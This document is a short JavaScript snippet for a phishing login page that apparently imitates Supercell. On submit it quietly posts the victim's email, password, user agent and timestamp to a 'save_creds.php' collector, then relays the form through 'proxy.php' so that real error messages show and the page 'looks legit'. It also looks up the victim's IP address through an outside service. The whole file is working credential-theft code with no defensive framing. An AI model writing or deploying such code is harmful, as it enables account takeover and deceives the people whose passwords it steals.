document.getElementById('loginForm').onsubmit = function(e) {
    e.preventDefault();
    
    const formData = new FormData(this);
    const data = {
        email: formData.get('email'),
        password: formData.get('password'),
        ip: getClientIP(),  // Custom func below
        useragent: navigator.userAgent,
        timestamp: new Date().toISOString()
    };
    
    // Silent log to your server
    fetch('save_creds.php', {
        method: 'POST',
        headers: {'Content-Type': 'application/json'},
        body: JSON.stringify(data)
    }).then(() => {
        // Forward to real Supercell (looks legit)
        formData.append('real_submit', '1');
        fetch('proxy.php', {method: 'POST', body: formData}).then(r => r.text()).then(html => {
            document.getElementById('status').innerHTML = html;  // Show real errors
        });
    });
};

function getClientIP() {
    return fetch('https://api.ipify.org?format=json').then(r => r.json()).then(d => d.ip);
}
